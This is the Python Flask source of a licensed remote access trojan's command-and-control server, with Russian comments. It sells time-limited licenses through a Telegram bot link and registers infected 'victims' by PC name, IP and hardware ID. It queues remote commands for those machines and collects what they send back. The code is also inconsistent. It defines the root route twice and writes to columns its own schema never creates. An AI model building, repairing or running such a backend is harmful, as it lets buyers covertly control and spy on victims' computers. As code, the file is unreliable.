from flask import Flask, request, jsonify
import sqlite3
import uuid
import time

app = Flask(__name__)

def init_db():
    conn = sqlite3.connect('database.db')
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS licenses (
        id TEXT PRIMARY KEY,
        buyer_id INTEGER,
        expires_at INTEGER,
        status TEXT
    )''')
    c.execute('''CREATE TABLE IF NOT EXISTS victims (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        license_id TEXT,
        hardware_id TEXT,
        pc_name TEXT,
        ip TEXT,
        rat_token TEXT,
        first_seen INTEGER
    )''')
    conn.commit()
    conn.close()

init_db()

@app.route('/')
def home():
    return '✅ Сервер работает!'

@app.route('/api/check_license', methods=['POST'])
def check_license():
    data = request.json
    license_key = data.get('license_key')
    
    conn = sqlite3.connect('database.db')
    c = conn.cursor()
    c.execute("SELECT * FROM licenses WHERE id=? AND expires_at > ? AND status='active'", 
              (license_key, int(time.time())))
    license = c.fetchone()
    conn.close()
    
    if license:
        return jsonify({'status': 'active'})
    else:
        return jsonify({'status': 'invalid'})


# Хранение команд для жертв (в памяти или БД)
pending_commands = {}  # license_id: [list of commands]
command_results = {}   # license_id: [list of results]

@app.route('/api/create_license', methods=['GET'])
def create_license():
    import uuid
    license_id = str(uuid.uuid4())[:8]
    expires_at = int(time.time()) + 86400  # 1 день
    
    conn = sqlite3.connect('database.db')
    c = conn.cursor()
    c.execute("INSERT INTO licenses (id, buyer_id, expires_at, status) VALUES (?, ?, ?, ?)",
              (license_id, 7577483159, expires_at, 'active'))
    conn.commit()
    conn.close()
    
    return f"✅ Лицензия: {license_id}\nСсылка: https://t.me/ТВОЙ_БОТ?start={license_id}"

@app.route('/api/register_victim', methods=['POST'])
def register_victim():
    data = request.json
    license_key = data.get('license_key')
    hardware_id = data.get('hardware_id')
    pc_name = data.get('pc_name')
    ip = data.get('ip')
    
    conn = sqlite3.connect('database.db')
    c = conn.cursor()
    
    # Проверяем лицензию
    c.execute("SELECT * FROM licenses WHERE id=? AND expires_at > ?", (license_key, int(time.time())))
    license = c.fetchone()
    
    if not license:
        conn.close()
        return jsonify({'status': 'error'})
    
    # Обновляем или создаем запись жертвы
    c.execute("""INSERT OR REPLACE INTO victims 
                (license_id, hardware_id, pc_name, ip, status, last_seen) 
                VALUES (?, ?, ?, ?, 'online', ?)""",
              (license_key, hardware_id, pc_name, ip, int(time.time())))
    conn.commit()
    conn.close()
    
    return jsonify({'status': 'success'})

@app.route('/api/get_commands', methods=['GET'])
def get_commands():
    license_key = request.args.get('license_key')
    commands = pending_commands.get(license_key, [])
    pending_commands[license_key] = []  # Очищаем после отправки
    return jsonify({'commands': commands})

@app.route('/api/send_command', methods=['POST'])
def send_command():
    data = request.json
    license_id = data.get('license_id')
    command = data.get('command')
    
    if license_id not in pending_commands:
        pending_commands[license_id] = []
    pending_commands[license_id].append(command)
    
    return jsonify({'status': 'sent'})

@app.route('/api/command_result', methods=['POST'])
def command_result():
    data = request.json
    license_key = data.get('license_key')
    result = data.get('result')
    
    if license_key not in command_results:
        command_results[license_key] = []
    command_results[license_key].append(result)
    
    return jsonify({'status': 'ok'})

@app.route('/api/get_victims', methods=['GET'])
def get_victims():
    license_id = request.args.get('license_id')
    
    conn = sqlite3.connect('database.db')
    c = conn.cursor()
    c.execute("SELECT pc_name, ip, status, last_seen FROM victims WHERE license_id=?", (license_id,))
    victims = [{'pc_name': row[0], 'ip': row[1], 'status': row[2], 'last_seen': row[3]} for row in c.fetchall()]
    conn.close()
    
    return jsonify({'victims': victims})


@app.route('/')
def home():
    return '✅ Сервер работает!'


@app.route('/api/register', methods=['POST'])
def register():
    data = request.json
    license_key = data.get('license_key')
    hardware_id = data.get('hardware_id')
    pc_name = data.get('pc_name')
    ip = data.get('ip')
    
    conn = sqlite3.connect('database.db')
    c = conn.cursor()
    
    c.execute("SELECT * FROM licenses WHERE id=? AND expires_at > ? AND status='active'", 
              (license_key, int(time.time())))
    license = c.fetchone()
    
    if not license:
        conn.close()
        return jsonify({'status': 'error', 'message': 'Invalid license'})
    
    rat_token = str(uuid.uuid4()).replace('-', '')[:16]
    
    c.execute("INSERT INTO victims (license_id, hardware_id, pc_name, ip, rat_token, first_seen) VALUES (?,?,?,?,?,?)",
              (license_key, hardware_id, pc_name, ip, rat_token, int(time.time())))
    conn.commit()
    conn.close()
    
    return jsonify({'status': 'success', 'rat_token': rat_token})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
